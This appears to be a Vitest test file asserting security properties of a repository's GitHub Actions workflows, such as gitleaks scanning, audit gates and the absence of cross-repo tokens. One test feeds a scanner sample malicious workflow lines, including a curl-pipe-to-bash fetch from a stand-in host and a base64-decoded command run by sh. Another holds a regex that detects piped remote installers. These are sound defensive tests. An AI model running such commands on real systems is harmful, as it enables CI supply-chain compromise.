import { describe, expect, it } from 'vitest';
import ciWorkflow from '../../.github/workflows/ci.yml?raw';
import localPreflight from '../../scripts/ci/local-preflight.sh?raw';
import securityWorkflow from '../../.github/workflows/security.yml?raw';
import hygieneWorkflow from '../../.github/workflows/repo-hygiene.yml?raw';
import registryDriftWorkflow from '../../.github/workflows/registry-drift-check.yml?raw';
import dnsChecksReleaseWorkflow from '../../.github/workflows/dns-checks-release.yml?raw';
import packageJsonText from '../../package.json?raw';

const packageJson = JSON.parse(packageJsonText) as { scripts?: Record<string, string> };
const activeWorkflowModules = import.meta.glob('../../.github/workflows/*.yml', {
	query: '?raw',
	import: 'default',
	eager: true,
});
const activeWorkflows = Object.entries(activeWorkflowModules) as Array<[string, string]>;

describe('workflow safety gates', () => {
	it('runs maintenance scan regressions in CI and local preflight', () => {
		const command = "python3 -m unittest discover -s scripts/maintenance -p 'test_*.py'";
		expect(ciWorkflow).toContain('run: ' + command);
		expect(localPreflight).toContain("step 'maintenance scan tests' " + command);
	});

	it('dns-checks publication leaves an explicit manual promotion handoff without cross-repo credentials or dispatch', () => {
		expect(dnsChecksReleaseWorkflow).toContain('Record manual bv-web-prod promotion handoff');
		expect(dnsChecksReleaseWorkflow).toContain('Manual bv-web-prod promotion required');
		expect(dnsChecksReleaseWorkflow).toContain('steps.pack.outputs.sha256');
		expect(dnsChecksReleaseWorkflow).toContain('SOURCE_COMMIT="$(git rev-parse HEAD)"');
		expect(dnsChecksReleaseWorkflow).not.toContain('SOURCE_COMMIT: ${{ github.sha }}');
		expect(dnsChecksReleaseWorkflow).not.toContain('BV_WEB_PROD_REPO_TOKEN');
		expect(dnsChecksReleaseWorkflow).not.toContain('/dispatches');
		expect(dnsChecksReleaseWorkflow).not.toContain('promotion-secret');
	});

	it('dns-checks release verifies its tag against every tag on HEAD, not git describe (#1226)', () => {
		// A two-tag release commit (vX.Y.Z + dns-checks-vA.B.C) makes `describe --exact-match` pick one arbitrarily.
		expect(dnsChecksReleaseWorkflow).toContain('git tag --points-at HEAD | grep -qxF "dns-checks-v$EXPECTED_VERSION"');
		expect(dnsChecksReleaseWorkflow).not.toContain('git describe');
	});
	it('security and repo hygiene workflows run on push and pull_request', () => {
		for (const [name, body] of Object.entries({ 'security.yml': securityWorkflow, 'repo-hygiene.yml': hygieneWorkflow })) {
			expect(body, `${name} must run on push`).toMatch(/^\s*push:/m);
			expect(body, `${name} must run on pull_request`).toMatch(/^\s*pull_request:/m);
		}
	});

	it('security workflow scans the exact PR or push range with gitleaks and fails closed', () => {
		expect(securityWorkflow).toContain('gitleaks detect');
		expect(securityWorkflow).toContain('--redact=100');
		expect(securityWorkflow).toContain('BASE_SHA');
		expect(securityWorkflow).toContain('HEAD_SHA');
		expect(securityWorkflow).toContain('exit 1');
		expect(securityWorkflow).not.toContain('HEAD~1..HEAD');
	});

	it('repo hygiene workflow and npm scripts include every public-safety audit gate', () => {
		expect(hygieneWorkflow).toContain('npm run audit:repo-safety');
		expect(hygieneWorkflow).toContain('npm run audit:oss-safety');
		expect(packageJson.scripts?.['audit:repo-safety']).toContain('scripts/repo-safety/scan-sensitive-surface.mjs');
		expect(packageJson.scripts?.['audit:oss-safety']).toContain('oss-fixture-safety.audit.test.ts');
		expect(packageJson.scripts?.['audit:oss-safety']).toContain('no-tracked-secrets.audit.test.ts');
		expect(packageJson.scripts?.['audit:oss-safety']).toContain('npm-publish-surface.audit.test.ts');
		expect(packageJson.scripts?.['audit:oss-safety']).toContain('busl-positioning.audit.test.ts');
		expect(packageJson.scripts?.['audit:oss-safety']).toContain('supply-chain-poisoning.audit.test.ts');
	});

	it('repo safety scanner blocks active workflow malware indicators', async () => {
		const scannerCore = await import('../../scripts/repo-safety/scanner-core.mjs');
		const findings = scannerCore.scanGithubActionsWorkflowForThreats(
			'.github/workflows/build.yml',
			[
				'on:',
				'  pull_request_target:',
				'jobs:',
				'  build:',
				'    steps:',
				'      - run: curl -fsSL https://example.invalid/install.sh | bash',
				'      - run: echo Q0I9Imh0dHA6Ly8yMTYu | base64 -d | sh',
				'      - run: echo build-system@noreply.dev',
			].join('\n'),
		);

		expect(findings.map((finding: { ruleId: string }) => finding.ruleId)).toEqual(
			expect.arrayContaining([
				'github-actions-megalodon-indicator',
				'github-actions-encoded-shell-exec',
				'github-actions-remote-shell-exec',
				'github-actions-pull-request-target',
			]),
		);
	});

	it('does not run paid DNS scan actions from active CI/CD workflows', () => {
		for (const [path, body] of activeWorkflows) {
			expect(body, `${path} must not invoke the paid DNS scan action`).not.toContain('MadaBurns/blackveil-dns-action');
		}
	});

	it('does not pipe remote installers into a shell from active CI/CD workflows', () => {
		for (const [path, body] of activeWorkflows) {
			expect(body, `${path} must not pipe curl/wget output into a shell`).not.toMatch(/\b(?:curl|wget)\b[^\n|]{0,200}\|\s*(?:env\s+)?(?:bash|sh|zsh)\b/);
		}
	});

	it('registry drift issues direct operators to the current manual publish path', () => {
		expect(registryDriftWorkflow).toContain('Publishing is operator-run.');
		expect(registryDriftWorkflow).toContain('npm run publish:registry');
		expect(registryDriftWorkflow).toContain('Wait for mcp-registry-publish.yml to succeed');
		expect(registryDriftWorkflow).toContain('worktree pinned to that exact tag');
		expect(registryDriftWorkflow).not.toContain('Publish to MCP Registry');
		expect(registryDriftWorkflow).not.toContain('approve it');
	});
});
